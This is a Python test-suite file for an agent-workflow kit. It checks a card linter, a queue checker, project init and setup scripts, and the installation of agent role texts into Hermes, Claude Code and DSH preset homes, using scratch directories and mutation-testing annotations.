    check("card-lint L06: `TODO` inside DRY-RUN PROOF is not a placeholder error; the same line one section further down is L06 at its own line; a stale `min=9` inside that section is skipped by the same guard (line 912), so it is no L16",
          ri == 0 and "CARD-LINT OK errors=0" in oi and not has(oi, "L06")
          and ra == 1 and rules(oa).get("L06") == [todo_line] and has(oa, "L06", "TODO")
          and rst == 0 and not has(ost, "L16")
          and "Traceback" not in oi + oa + ost, (oi, oa, ost, todo_line))

    # ---- C4-04: a RED PROOF section with only blank lines is empty (kills S14)
    blank = R.replace("n/a - characterization: the check must pass on the first run", "\n\n")
    real = R.replace("n/a - characterization: the check must pass on the first run", "\n\nFAIL x")
    rp_line = line_of(R, "## RED PROOF")
    rb, ob = lint(blank)
    rr, orr = lint(real)
    check("card-lint L35: a RED PROOF of two blank lines is empty (line = the RED PROOF heading); with `FAIL x` below them the empty message is gone and the ROTE wording rule reports instead",
          rb == 1 and rules(ob).get("L35") == [rp_line] and has(ob, "L35", "empty")
          and rr == 1 and not has(orr, "L35", "empty") and has(orr, "L35", "ROTE")
          and "Traceback" not in ob + orr, (ob, orr, rp_line))

    # ---- C4-05: four OWNS shapes are refused, a plain path is not (kills S89)
    shapes = (("src" + chr(92) + "a.py", "backslash"), ("src/../a.py", "dotdot"), ("C:/a.py", "drive"), ("/etc/a.py", "absolute"))
    seen, bad = [], []
    for shape, label in shapes:
        rshape, oshape = lint(R.replace("- src/a.py\n", "- " + shape + "\n"))
        seen.append((label, rshape, [x for x in oshape.splitlines() if "L07" in x]))
        if not (rshape == 1 and rules(oshape).get("L07") == [1] and has(oshape, "L07", "project-relative") and "Traceback" not in oshape):
            bad.append(label)
    rplain, oplain = lint(R)
    check("card-lint L07: OWNS `src`+backslash+`a.py`, `src/../a.py`, `C:/a.py` and `/etc/a.py` are each refused at line 1 with the project-relative message; `src/a.py` is not",
          not bad and rplain == 0 and not has(oplain, "L07", "project-relative") and "Traceback" not in oplain,
          (seen, bad, rplain, oplain))

    # ---- C4-06: a malformed Status line is reported at that line (kills S71)
    bad_status = R.replace("Status: READY | Lane: ROTE | Depends: - | Module: - | Author decisions needed: none", "Status: READY | Lane: ROTE | Depends: -")
    rs, ostatus = lint(bad_status)
    status_line = line_of(bad_status, "Status: READY | Lane: ROTE | Depends: -")
    check("card-lint L03: a Status line missing `Module:` and `Author decisions needed:` -> L03 at the line that holds it",
          rs == 1 and rules(ostatus).get("L03") == [status_line] and has(ostatus, "L03", "malformed")
          and "Traceback" not in ostatus, (ostatus, status_line))

    # ---- C4-07: _overlap with an empty tail, and with two incompatible tails (kills S82)
    Q = new_project(work, "gaps5q")
    aw(Q, "gate", "baseline")
    aw(Q, "ratchet", "--raise", "3", "--i-am-architect")
    aw(Q, "integrity", "--write-baseline", "--i-am-architect")
    for cid, owns in (("T-061", "src/k*"), ("T-062", "src/kb*"), ("T-063", "src/k*.py"), ("T-064", "src/kb*.txt"), ("T-065", "lib/k*")):
        put(Q, ".hermes/plans/cards/" + cid + ".md", LINT_CARD_ROTE.replace("T-050", cid).replace("src/a.py", owns))

    def queue(name, a, b):
        put(Q, ".hermes/plans/cards/" + name + ".md", "# QUEUE\nChain: base=3 | " + a + ":+0 " + b + ":+0 | final=3\nQUEUE DONE 0 PASS / 0 FAIL / 0 STOP\n")
        return aw(Q, "queue-check", ".hermes/plans/cards/" + name + ".md")
    q1, oq1 = queue("QUEUE_g5a", "T-061", "T-062")
    q2, oq2 = queue("QUEUE_g5b", "T-065", "T-061")
    q3, oq3 = queue("QUEUE_g5c", "T-063", "T-064")
    check("queue-check: `src/k*` and `src/kb*` (empty tails) overlap -> FAIL naming T-062; `src/k*` and `lib/k*` do not; `src/k*.py` and `src/kb*.txt` do not (two non-empty tails that end differently)",
          q1 == 1 and has(oq1, "overlap", "T-062") and has(oq1, "T-061")
          and q2 == 0 and "QUEUE-CHECK OK" in oq2 and q3 == 0 and "QUEUE-CHECK OK" in oq3
          and "Traceback" not in oq1 + oq2 + oq3, (oq1, oq2, oq3))

    # ---- C4-08: a number in prose is allowed only in the proof text (kills S70)
    num = R.replace(ROW2, '| 2 | `timeout --signal=KILL 30 bash -o pipefail -c \'python3 -c "print(1)" | tail -1\'` | `12345 items` |')
    proved = num.replace("GATE OK count=3 min=3\n", "GATE OK count=3 min=3\nseen count=12345\n")
    rn, on = lint(num)
    rn2, on2 = lint(proved)
    check("card-lint L18: `12345` in a STEPS Expected is reported (not in {chain,floor} nor the proof); the same card with `12345` inside DRY-RUN PROOF is silent",
          rn == 1 and has(on, "L18", "12345") and rn2 == 0 and not has(on2, "L18")
          and "Traceback" not in on + on2, (on, on2))

    # ---- C4-09: a module row without a wave is wave 0, an empty OWNS cell is no owner (kills S27)
    MOD = new_project(work, "gaps5mod")
    head = "# MODULES\n| ID | Module | Purpose | OWNS | Depends | Wave | Gate | Decides | Status |\n|---|---|---|---|---|---|---|---|---|\n"
    put(MOD, ".hermes/plans/MODULES.md", head + "| M-01 | core | the core | src/*.py | - | - | gate | architect | TODO |\n"
        "| M-02 | api | the api | lib/*.py | M-01 | W-1 | gate | architect | TODO |\n")
    rm1, om1 = aw(MOD, "modules")
    put(MOD, ".hermes/plans/MODULES.md", head + "| M-01 | core | the core |  | - | W-1 | gate | architect | TODO |\n")
    rm2, om2 = aw(MOD, "modules")
    check("modules: a row with no wave is the only error and the wave counts as 0, so a W-1 module may depend on it (no same/later-wave error); a row with an empty OWNS cell -> MODULES OK modules=1 waves=1 and no Traceback",
          rm1 == 1 and "MODULES FAIL 1" in om1 and has(om1, "M-01", "Wave") and not has(om1, "same/later")
          and rm2 == 0 and "MODULES OK modules=1 waves=1" in om2 and "Traceback" not in om1 + om2, (om1, om2))

    # ---- C4-10: bash -n errors carry the shell's own words (kills S38)
    badsh = R.replace(BLK, "```bash\ncat > src/a.py <<'EOF'\nx = 1\nEOF\necho \"unterminated\n```\n")
    rsh, osh = lint(badsh)
    rok, ook = lint(R)
    check("card-lint L23: a ```bash block with an unterminated double quote -> one L23 line carrying `bash -n:` and the shell's `unexpected EOF` (the first run is captured, so the shell text appears once, not twice); the valid block gives no such line",
          rsh == 1 and has(osh, "L23", "bash -n:") and "unexpected EOF" in osh and osh.count("unexpected EOF") == 1
          and rok == 0 and "bash -n:" not in ook and "Traceback" not in osh + ook, (osh, ook))

    # ---- C4-11: ~~~ fences are blocks, an unclosed fence ends at EOF, a heredoc needs its terminator (kills S77)
    tilde = R.replace(BLK, "~~~bash\ncp tmp/x.txt src/b.py\n~~~\n")
    unclosed = R.replace(BLK, "```bash\ncat > src/a.py <<'EOF'\nx = 1\nEOF\n")
    noend = R.replace(BLK, "```bash\ncat > src/a.py <<'EOF'\nx = 1\n```\n")
    rti, oti = lint(tilde)
    run, oun = lint(unclosed)
    rne, one = lint(noend)
    check("card-lint fences: a `~~~bash` block closed by `~~~` is a command section (its `cp` line is a write target outside OWNS); a ``` fence never closed runs to the last line with no Traceback; a heredoc without its `EOF` line -> L23 `heredoc EOF has no closing line`, with it -> silent",
          rti == 1 and has(oti, "L10", "src/b.py")
          and "Traceback" not in oun and "missing H2" in oun
          and rne == 1 and has(one, "L23", "heredoc") and "Traceback" not in oti + oun + one, (oti, oun, one))


def section_gaps_mod3(work: Path):
    """Behaviour that a one-token change of learn.py, init_project.py, setup_project.py or worker_report.py could alter
    with the suite still green, third series. Replays the survivors of wk/D3_learn.jsonl, wk/D3_init.jsonl,
    wk/D3_setup.jsonl and wk/D3_report.jsonl; every check names the rows it kills."""
    print("\n-- gaps, third series: module tools")
    py = sys.executable
    LRN = str(KIT / "payload/tools/learn.py")
    INIT = str(KIT / "init_project.py")
    SETUP = str(KIT / "setup_project.py")

    def put(P, rel, data):
        (P / rel).parent.mkdir(parents=True, exist_ok=True)
        (P / rel).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))

    def ini(*a):
        return sh([py, "-B", INIT, *a], cwd=work)

    # ================= learn.py: empty-pass, the CHK/AUD exemption =================
    d = work / "d3_empty_pass"
    put(d, ".hermes/plans/WORKLOG.md",
        "## 2026-11-09T10:00:00+02:00 | T-801 | PASS\n- Files: none\n"
        "## 2026-11-09T10:01:00+02:00 | CHK-801 | PASS\n- Files: none\n"
        "## 2026-11-09T10:02:00+02:00 | AUD-801 | PASS\n- Files: none\n")
    rc, out = sh([py, "-I", "-B", LRN, str(d)], cwd=work)
    # kills learn.py:73 row 64 (cur[0] -> cur[1]: the exemption reads the status, so CHK and AUD lose it)
    check("learn.py: a PASS whose `- Files:` line lists no file is an empty-pass for T-801 and never for a CHK or an AUD card -> 'empty-pass | T-801 PASS lists no changed file, WORKLOG.md:2', LEARN SUGGEST 1 and neither id named (a cur[1] exempts nobody)",
          rc == 0 and (out.strip().splitlines() or [""])[-1] == "LEARN SUGGEST 1"
          and "empty-pass | T-801 PASS lists no changed file, WORKLOG.md:2" in out
          and "CHK-801" not in out and "AUD-801" not in out and "Traceback" not in out, out)

    # ================= init_project.py: a GUIDE.md when .hermes/plans is already there =================
    G1 = work / "d3_guide_plain"
    put(G1, ".hermes/plans/NOTES.md", "one file the owner already has\n")
    r1, o1 = ini(str(G1), "--lang", "en")
    g1 = G1 / ".hermes/plans/GUIDE.md"
    had = g1.is_file()
    (G1 / ".hermes").rename(G1 / ".hermes.off")
    r2, o2 = ini(str(G1), "--lang", "en")
    # init_project.py:180 row 52 (parents=True -> False) SURVIVED: the payload ships .hermes/plans files, so the loop
    # above line 180 recreates .hermes on every install and the mkdir there always finds its parent (measured; SURVIVED-AFTER)
    check("init_project.py plain install (line 178-181): a target that already holds .hermes/plans (one file, no GUIDE.md) and the same target with no .hermes level at all -> exit 0, no Traceback and .hermes/plans/GUIDE.md written both times (the payload loop recreates .hermes before the guide is written)",
          had and r1 == 0 and r2 == 0 and "Traceback" not in o1 + o2 and g1.is_file(), (r1, o1[-200:], r2, o2[-200:]))

    G2 = work / "d3_guide_stage"
    G2.mkdir(parents=True, exist_ok=True)
    ini(str(G2), "--lang", "en")
    g2 = G2 / ".hermes/plans/GUIDE.md"
    put(G2, ".hermes/plans/GUIDE.md", g2.read_bytes() + b"\nEDITED-1\n")
    put(G2, "kit_stage/.hermes/plans/keep.md", "one file the owner already has\n")
    r3, o3 = ini(str(G2), "--lang", "en")
    kd = G2 / "kit_stage/.hermes/plans/GUIDE.md"
    kd3 = kd.is_file()
    (G2 / "kit_stage").rename(G2 / "kit_stage.off")
    put(G2, ".hermes/plans/GUIDE.md", g2.read_bytes() + b"\nEDITED-2\n")
    r4, o4 = ini(str(G2), "--lang", "en")
    # kills init_project.py:187 row 41 (parents=True -> False: FileNotFoundError on the missing kit_stage/.hermes level,
    # reached only when kit_stage/ is absent: the first run keeps the spec's already-present directory)
    check("init_project.py staged branch (line 183-188): an edited .hermes/plans/GUIDE.md with kit_stage/.hermes/plans already there and with no kit_stage at all -> exit 0, no Traceback, kit_stage/.hermes/plans/GUIDE.md written both times (mkdir parents=True; False dies on the missing level)",
          kd3 and r3 == 0 and r4 == 0 and "Traceback" not in o3 + o4 and kd.is_file(), (r3, o3[-200:], r4, o4[-200:]))

    # ================= setup_project.py: the owner order =================
    gname = work / "d3_git_named"
    gname.write_bytes(b"[user]\n\tname = GitName\n\temail = t@e.invalid\n")
    gnone = work / "d3_git_empty"
    gnone.write_bytes(b"")
    sysname = subprocess.run(["git", "config", "user.name"], capture_output=True, text=True,
                             env=dict(os.environ, GIT_CONFIG_GLOBAL=str(gnone))).stdout.strip()
    cases = [("d3_own_git", str(gname), {"USERNAME": "EnvUser", "USER": "EnvUser2"}, "GitName")]
    if sysname:
        print(f"BLOCKED D3-03 b-d: `git config user.name` still returns {sysname!r} with an empty GIT_CONFIG_GLOBAL")
    else:
        cases += [("d3_own_username", str(gnone), {"USERNAME": "EnvUser", "USER": "EnvUser2"}, "EnvUser"),
                  ("d3_own_user", str(gnone), {"USER": "EnvUser2"}, "EnvUser2"),
                  ("d3_own_none", str(gnone), {}, "Owner")]
    got = []
    for dname, gcfg, extra, want in cases:
        d = work / dname
        d.mkdir(parents=True, exist_ok=True)
        e = os.environ.copy()
        e.pop("USERNAME", None)
        e.pop("USER", None)
        e.update(extra)
        e["GIT_CONFIG_GLOBAL"] = gcfg
        r = subprocess.run([py, "-B", SETUP, str(d), dname], cwd=str(d), stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, encoding="utf-8", errors="replace", env=e, timeout=120)
        ag = d / "AGENTS.md"
        txt = ag.read_text(encoding="utf-8", errors="replace") if ag.is_file() else ""
        got.append((want, r.returncode, f"(owner: {want}," in txt))
    # kills setup_project.py:27 rows 13 (or -> and before USER: the USER case names "Owner") and 18 (and between
    # USERNAME and USER: the USERNAME case names USER); the env is os.environ.copy() with the two variables popped
    check("setup_project.py owner order git name, USERNAME, USER, Owner -> the installed AGENTS.md carries (owner: GitName, with a git name, (owner: EnvUser, with only USERNAME, (owner: EnvUser2, with only USER and (owner: Owner, with neither (an `and` in the or-chain names the wrong one)",
          [w for w, _, _ in got][0] == "GitName" and all(rc == 0 and ok for _, rc, ok in got), got)

    # ================= worker_report.py: the arguments reach aw.py =================
    W = new_project(work, "gaps_wr")
    rb, ob = sh([py, "-I", "-B", "tools/worker_report.py", "--bogus"], cwd=W)
    rn, on = sh([py, "-I", "-B", "tools/worker_report.py"], cwd=W)
    rep = W / ".hermes/plans/REPORT_latest.md"
    # kills worker_report.py:6 row 2 (argv[1:] -> argv[2:]: the first argument is dropped, aw.py report runs green)
    check("worker_report.py forwards every argument to aw.py -> `--bogus` comes back as the engine's refusal ('unknown flag --bogus', exit 2) and no argument writes the report ('REPORT written', exit 0); an argv[2:] slice drops the flag and the report runs instead",
          rb == 2 and "unknown flag --bogus" in ob and rn == 0 and "REPORT written" in on and rep.is_file(), (rb, ob, rn, on))

    # ================= init_project.py: exec bits on the installed scripts (POSIX only) =================
    if os.name == "posix":
        EX = work / "d3_exec"
        rex, oex = ini(str(EX), "--lang", "en")
        # payload holds AGENTS.md and tools/ only: the installed tree has no init_project.py, so the name clause of
        # line 174 cannot be seen there (BLOCKED in wk/REPORT.md); tools/kit.env is neither .sh nor .py and must stay plain
        want_x = ("tools/gate.sh", "tools/re_audit.sh", "tools/aw.py")
        bits = {f: (os.stat(EX / f).st_mode & 0o100) for f in want_x if (EX / f).is_file()}
        env_x = os.stat(EX / "tools/kit.env").st_mode & 0o100 if (EX / "tools/kit.env").is_file() else -1
        md_x = os.stat(EX / "AGENTS.md").st_mode & 0o100 if (EX / "AGENTS.md").is_file() else -1
        # kills init_project.py:174 rows 7 (and -> or: every path under tools, tools/kit.env included, gets the bit)
        # and 29 (or -> and: only the three named paths get it, tools/aw.py does not)
        check("init_project.py marks the installed tools/gate.sh, tools/re_audit.sh and tools/aw.py user-executable and leaves tools/kit.env and AGENTS.md alone (the .sh/.py under tools rule; an `or` gives kit.env the bit, an `and` takes it from aw.py)",
              rex == 0 and len(bits) == 3 and all(bits.values()) and not env_x and not md_x, (rex, bits, env_x, md_x))
    else:
        skip("init_project.py exec bits", "Windows has no exec bit: UNMEASURED on Linux and macOS")


ROLE_NAMES = ("strategist", "card-engineer", "worker", "helper", "conductor")
ROLE_MAX = 12000   # bytes per role text
ROLE_BANNED = (   # a role text ships to strangers: nothing of one owner and nothing that goes stale (names escaped/split: not spelled here)
    ("personal path", re.compile(r"[A-Za-z]:[\\/]|/[a-z]/Users/|/Users/\w|/home/\w|USERPROFILE|LOCALAPPDATA|~[\\/]\.dsh")),
    ("owner name", re.compile("\u0418\u0432\u043e|\\bI" "vo\\b|(?i:min" "tstorm|\\bmin" "ts)")),
    ("e-mail address", re.compile(r"[\w.+-]+@[\w-]+\.[A-Za-z]{2,}")),
    ("model id", re.compile(r"(?i)\b(claude-[a-z0-9]|(opus|sonnet|haiku|fable)[- ]?\d|gpt-?\d|gemini[- ]?\d|deepseek-v\d|qwen-?\d|llama-?\d)")),
    ("price", re.compile(r"[$\u20ac\u00a3]\s?\d|\d\s?(\$|\u20ac|\u00a3|USD\b|EUR\b|BGN\b|\u043b\u0432)")),
)


def section_roles(work: Path, kit: Path = KIT):
    """S-233: five generic role texts, nothing of one owner in them, and one source for the two Hermes souls."""
    print("\n-- roles (S-233: generic role texts; the two Hermes souls are copies)")
    blobs = {n: (kit / f"roles/{n}.md").read_bytes() if (kit / f"roles/{n}.md").is_file() else b"" for n in ROLE_NAMES}
    size = [f"{n}.md={len(b)}" for n, b in blobs.items() if not 0 < len(b) <= ROLE_MAX]
    check("r1 roles/ has strategist, card-engineer, worker, helper and conductor .md, each non-empty and at most 12000 bytes", not size, size)
    hits = []
    for n, b in blobs.items():
        for i, line in enumerate(b.decode("utf-8", "replace").split("\n"), 1):
            hits += [f"{n}.md:{i} {kind}: {ascii(m.group(0))}" for kind, rx in ROLE_BANNED for m in [rx.search(line)] if m]
    check("r2 no role text holds a personal path, the owner's name, an e-mail address, a concrete model id or a price", all(blobs.values()) and not hits,
          hits or "a role file is missing")
    diff = [s for s, r in (("hermes-architect", "card-engineer"), ("hermes-worker", "worker"))
            if not blobs[r] or (kit / f"profiles/{s}.SOUL.md").read_bytes() != blobs[r]]
    check("r3 profiles/hermes-architect.SOUL.md and hermes-worker.SOUL.md are byte copies of roles/card-engineer.md and worker.md", not diff, diff)


def section_install(work: Path, kit: Path = KIT):
    """S-234: install_roles.py for Hermes and Claude Code, and the `roles` line of doctor. Every run is pointed at scratch homes."""
    print("\n-- install roles (S-234: scratch homes only)")
    base = work / "roles install"
    base.mkdir(parents=True)
    names = ("aw-strategist", "architect", "worker", "aw-helper", "aw-conductor")   # the defaults, in ROLE_NAMES order
    nowhere = {"HERMES_HOME": str(base / "no-hermes"), "CLAUDE_CONFIG_DIR": str(base / "no-claude"), "DSH_HOME": str(base / "no-dsh")}  # a forgotten --home lands here

    def ir(*a, home=None, k=kit, cwd=base):
        return sh([sys.executable, "-I", "-B", k / "install_roles.py", *a, *(["--home", home] if home else [])], cwd=cwd, env=nowhere)

    def tree(d):
        return {p.relative_to(d).as_posix(): (p.read_bytes(), p.stat().st_mtime_ns) for p in sorted(d.rglob("*")) if p.is_file()} if d.is_dir() else {}

    def hermes_home(name, profiles=names):
        h = base / name
        for n in profiles:
            (h / "profiles" / n).mkdir(parents=True, exist_ok=True)
        h.mkdir(exist_ok=True)
        return h

    def states(out):
        return dict(re.findall(r"^ROLE (\S+) (MISSING|SAME|OUTDATED|CHANGED)\b", out, re.M))

    def soul(h, i):
        return h / "profiles" / names[i] / "SOUL.md"

    def role_text(k, r):
        t = (k / f"roles/{r}.md").read_bytes()
        return (k / "roles/strategist.md").read_bytes() + b"\n" + t if r == "conductor" else t

    H = hermes_home("h1")
    rc, out = ir("--target", "hermes", home=H)
    rcc, outc = ir("--target", "hermes", "--check", home=H)
    check("i1 hermes: without --apply the plan lists five MISSING roles and writes nothing; --check exits 1",
          rc == 0 and states(out) == dict.fromkeys(ROLE_NAMES, "MISSING") and rcc == 1 and states(outc) == states(out) and tree(H) == {}, (rc, rcc, out, outc))
    rc, out = ir("--target", "hermes", "--apply", home=H)
    rcc, outc = ir("--target", "hermes", "--check", home=H)
    check("i2 hermes: --apply writes each role text to its profile SOUL.md and records it; then --check says five SAME, exit 0",
          rc == 0 and rcc == 0 and states(outc) == dict.fromkeys(ROLE_NAMES, "SAME") and all(soul(H, i).read_bytes() == role_text(kit, r) for i, r in enumerate(ROLE_NAMES))
          and (H / "profiles/.aw-roles.json").is_file(), (rc, rcc, out, outc))
    before = tree(H)
    rc, out = ir("--target", "hermes", "--apply", home=H)
    check("i3 hermes: a second --apply writes nothing (bytes and mtimes unchanged)", rc == 0 and tree(H) == before, (rc, out))
    mine = b"# my own words\n"
    soul(H, 2).write_bytes(mine)
    rc, out = ir("--target", "hermes", "--apply", home=H)
    rcc, _ = ir("--target", "hermes", "--check", home=H)
    check("i4 hermes: an edited soul is CHANGED, --apply says so, exits 1 and leaves its bytes; --check exits 1",
          rc == 1 and rcc == 1 and states(out).get("worker") == "CHANGED" and "never touched" in out and soul(H, 2).read_bytes() == mine, (rc, rcc, out))
    K = base / "newer kit"
    shutil.copytree(kit / "roles", K / "roles")
    shutil.copy2(kit / "install_roles.py", K / "install_roles.py")
    old = soul(H, 3).read_bytes()
    (K / "roles/helper.md").write_bytes(old + b"\nOne more rule.\n")
    rc0, out0 = ir("--target", "hermes", home=H, k=K)
    rc1, out1 = ir("--target", "hermes", "--role", "helper", "--apply", home=H, k=K)
    baks = list(soul(H, 3).parent.glob("SOUL.md.bak-*"))
    check("i5 hermes: a newer kit text is OUTDATED in the plan; --apply --role helper replaces it and keeps a backup of the old bytes",
          states(out0).get("helper") == "OUTDATED" and rc1 == 0 and soul(H, 3).read_bytes() == old + b"\nOne more rule.\n" and len(baks) == 1
          and baks[0].read_bytes() == old, (rc0, out0, rc1, out1, baks))
    C = base / "c1"
    C.mkdir()
    rc0, out0 = ir("--target", "claude", home=C)
    planned = tree(C)
    rc, out = ir("--target", "claude", "--apply", home=C)
    rcc, outc = ir("--target", "claude", "--check", home=C)
    bad = []
    for r in ROLE_NAMES:
        p = C / f"agents/aw-{r}.md"
        t = p.read_bytes() if p.is_file() else b""
        m = re.match(rb"---\nname: aw-" + r.encode() + rb"\ndescription: \"[^\"\n]+\"\n---\n\n", t)
        if not m or t[m.end():] != role_text(kit, r):
            bad.append((r, t[:120]))
    check("i6 claude: plan writes nothing; --apply writes agents/aw-<role>.md with name and description front matter before the role text; --check exit 0",
          rc0 == 0 and planned == {} and states(out0) == dict.fromkeys(ROLE_NAMES, "MISSING") and rc == 0 and rcc == 0 and not bad, (rc0, rc, rcc, bad, out, outc))
    S = hermes_home("h2", profiles=names[1:3])
    stock = "You are the stock persona \u2014 nobody wrote me."
    (S / "hermes-agent/hermes_cli").mkdir(parents=True)
    (S / "hermes-agent/hermes_cli/default_soul.py").write_text("DEFAULT_SOUL_MD = (\n    " + ascii(stock) + "\n)\n", encoding="utf-8", newline="")
    soul(S, 1).write_bytes(stock.encode("utf-8") + b"\r\n")
    soul(S, 2).write_bytes(stock.encode("utf-8") + b" Mine now.\n")
    rc0, out0 = ir("--target", "hermes", home=S)
    rc, out = ir("--target", "hermes", "--apply", home=S)
    st = states(out)
    check("i7 hermes: the untouched stock soul counts as MISSING and is replaced with a backup, an edited one is CHANGED, and no profile folder is "
          "created (the plan names `hermes profile create`)",
          rc == 1 and states(out0).get("card-engineer") == "MISSING" and st.get("card-engineer") == "SAME" and "(was MISSING, backup SOUL.md.bak-" in out and soul(S, 1).read_bytes() == role_text(kit, "card-engineer") and len(list(soul(S, 1).parent.glob("SOUL.md.bak-*"))) == 1
          and st.get("worker") == "CHANGED" and soul(S, 2).read_bytes().endswith(b"Mine now.\n") and not (S / "profiles/aw-helper").exists()
          and "hermes profile create aw-helper" in out, (rc, out))
    proj = base / "proj"
    (proj / "tools").mkdir(parents=True)
    (proj / "tools/kit.env").write_text("PROFILE_HELPER=my-helper\n", encoding="utf-8", newline="")
    E = hermes_home("h3", profiles=("my-helper",))
    rc, out = ir("--target", "hermes", "--role", "helper", "--apply", home=E, cwd=proj)
    (proj / "tools/kit.env").write_text("PROFILE_PLAN=architect\n", encoding="utf-8", newline="")
    rc2, out2 = ir("--target", "hermes", "--role", "strategist", "--apply", home=hermes_home("h4"), cwd=proj)
    X = base / "p1"
    rcp, outp = ir("--target", "print", "--role", "worker", home=X)
    check("i8 profile names come from the PROFILE_* keys of tools/kit.env; two roles on one file are refused (rc 2, nothing written); "
          "--target print shows the text and writes nothing",
          rc == 0 and (E / "profiles/my-helper/SOUL.md").is_file() and rc2 == 2 and tree(base / "h4") == {} and rcp == 0
          and (kit / "roles/worker.md").read_text(encoding="utf-8").strip() in outp and not X.exists() and not (base / "no-hermes").exists()
          and not (base / "no-claude").exists(), (rc, out, rc2, out2, rcp, outp[:200]))

    P = new_project(work, "roles_doctor")
    envf = P / "tools/kit.env"
    txt = re.sub(r"(?m)^KIT_HOME=.*$", lambda m: f"KIT_HOME={kit.as_posix()}", envf.read_text(encoding="utf-8"))
    envf.write_text(txt, encoding="utf-8", newline="")
    D, DC = hermes_home("h5"), base / "c5"

    def doc():
        rc, out = aw(P, "doctor", env={**os.environ, "HERMES_HOME": str(D / "profiles/worker"), "CLAUDE_CONFIG_DIR": str(DC), "DSH_HOME": str(base / "no-dsh")})
        return rc, out, next((l for l in out.splitlines() if re.match(r"DOCTOR \w+ roles:", l)), "")

    rc, out, line = doc()
    want = f'python3 "{(kit / "install_roles.py").as_posix()}" --target hermes --apply'
    check("d1 doctor: roles not installed -> WARN naming the five missing roles and the exact install command, never FAIL (HERMES_HOME of a profile resolves to its root)",
          rc == 0 and line.startswith("DOCTOR WARN roles: hermes:") and all(r in line for r in ROLE_NAMES) and want in line, (rc, line or out))
    ir("--target", "hermes", "--apply", home=D)
    rc, out, line = doc()
    check("d2 doctor: after --apply -> OK roles", rc == 0 and line.startswith("DOCTOR OK roles: hermes:"), (rc, line or out))
    # S-302 (AUD-225): which target doctor names; missing roles count before outdated ones. Every home is a fixture.
    import hashlib

    def aged_host(root, target, gone=(), old=()):
        ir("--target", target, "--apply", home=root, cwd=P)
        mf = root / ("profiles" if target == "hermes" else "presets") / ".aw-roles.json"
        m = json.loads(mf.read_text(encoding="utf-8"))
        for rel in gone:
            (root / rel).unlink()
        for rel in old:     # a file the installer wrote and the kit has changed since: OUTDATED
            (root / rel).write_bytes(b"old\n")
            m[rel] = hashlib.sha256(b"old\n").hexdigest()
        mf.write_text(json.dumps(m), encoding="utf-8", newline="\n")

    def two_hosts(tag, hermes, dsh):
        H, U = hermes_home("h302" + tag), base / ("u302" + tag)
        aged_host(H, "hermes", **hermes)
        aged_host(U / ".aw-kit/dsh-roles", "dsh", **dsh)
        rc, out = aw(P, "doctor", env={**os.environ, "HERMES_HOME": str(H / "profiles/deepseek-worker"), "CLAUDE_CONFIG_DIR": str(DC),
                                       "DSH_HOME": str(U / ".dsh"), "HOME": str(U), "USERPROFILE": str(U)})
        return rc, next((l for l in out.splitlines() if re.match(r"DOCTOR \w+ roles:", l)), out)

    souls = [f"profiles/{n}/SOUL.md" for n in names]
    presets = [f"presets/{r}.patch.yml" for r in ROLE_NAMES]
    rc, line = two_hosts("a", {"gone": souls[:2]}, {"old": presets[:3]})
    check("s302-k1 doctor: Hermes lacks two roles, DSH has three outdated -> WARN names dsh and `--target dsh --apply`",
          rc == 0 and line.startswith("DOCTOR WARN roles: dsh: outdated ") and "--target dsh --apply" in line, (rc, line))
    rc, line = two_hosts("b", {"old": souls[:3]}, {"gone": presets[:2]})
    check("s302-k2 doctor: Hermes has three outdated roles, DSH lacks two -> WARN names hermes and `--target hermes --apply`",
          rc == 0 and line.startswith("DOCTOR WARN roles: hermes: outdated ") and "--target hermes --apply" in line, (rc, line))
    rc, line = two_hosts("c", {}, {"old": presets[:3]})
    check("s302-k3 doctor: Hermes complete, DSH outdated -> OK hermes",
          rc == 0 and line.startswith("DOCTOR OK roles: hermes:"), (rc, line))
    envf.write_text(re.sub(r"(?m)^KIT_HOME=.*$", "KIT_HOME=" + (base / "gone").as_posix(), txt), encoding="utf-8", newline="")
    rc, out, line = doc()
    envf.write_text(re.sub(r"(?m)^KIT_HOME=.*\n", "", txt), encoding="utf-8", newline="")
    rc2, out2, line2 = doc()
    check("d3 doctor: a KIT_HOME with no kit, or no KIT_HOME -> WARN roles with that reason, never FAIL",
          rc == 0 and rc2 == 0 and line.startswith("DOCTOR WARN roles:") and "gone" in line and line2.startswith("DOCTOR WARN roles:") and "KIT_HOME" in line2,
          (rc, line, rc2, line2))


def section_dsh(work: Path, kit: Path = KIT):
    """S-235: install_roles.py --target dsh writes a bundle of agent presets. Scratch homes only; the DSH folder is never written."""
    print("\n-- DSH presets (S-235: scratch bundle folders only)")
    base = work / "dsh presets"
    user, dshome = base / "user", base / "user/.dsh"
    dshome.mkdir(parents=True)
    (dshome / "cordis.patch.yml").write_bytes(b"# the user's own\n")
    env = {"HOME": str(user), "USERPROFILE": str(user), "DSH_HOME": str(dshome),
           "HERMES_HOME": str(base / "no-hermes"), "CLAUDE_CONFIG_DIR": str(base / "no-claude")}

    def ir(*a, home=None, k=kit, cwd=base):
        return sh([sys.executable, "-I", "-B", k / "install_roles.py", *a, *(["--home", home] if home else [])], cwd=cwd, env=env)

    def tree(d):
        return {p.relative_to(d).as_posix(): (p.read_bytes(), p.stat().st_mtime_ns) for p in sorted(d.rglob("*")) if p.is_file()} if d.is_dir() else {}

    def states(out):
        return dict(re.findall(r"^ROLE (\S+) (MISSING|SAME|OUTDATED|CHANGED)\b", out, re.M))

    def load(p):
        try:    # the patch is JSON plus `!!js` tags; DSH reads it as YAML 1.2
            return json.loads(p.read_text(encoding="utf-8").replace("!!js ", ""))
        except (OSError, ValueError):
            return None

    def entry_problem(rows):   # the rule of DSH's preset registry: a list of rows, each with a name; a group holds a list
        if not isinstance(rows, list):
            return "not a list"
        for r in rows:
            if not (isinstance(r, dict) and isinstance(r.get("name"), str) and r["name"]):
                return f"row without a name: {r!r}"[:120]
            if r.get("group") is True and entry_problem(r.get("config")):
                return f"group {r['name']}: {entry_problem(r.get('config'))}"
        return None

    def preset(home, role):
        doc = load(home / f"presets/{role}.patch.yml")
        try:
            (row,), = [p["insert"] for p in doc]
            assert row["name"] == "@deepseek-ai/dsh-agent-preset" and row["id"] == "preset-awkit-" + role
            c = row["config"]
            assert c["id"] == "awkit-" + role and c["name"] and c["description"] and isinstance(c["order"], int)
            return c
        except (AssertionError, KeyError, TypeError, ValueError):
            return None

    def plugins(c):
        return {r["id"]: r for r in c["plugins"]}

    def agents(c):
        return {r["config"]["toolName"]: r["config"] for r in c["plugins"] if r["name"].endswith("/dsh-tool-subagent")}

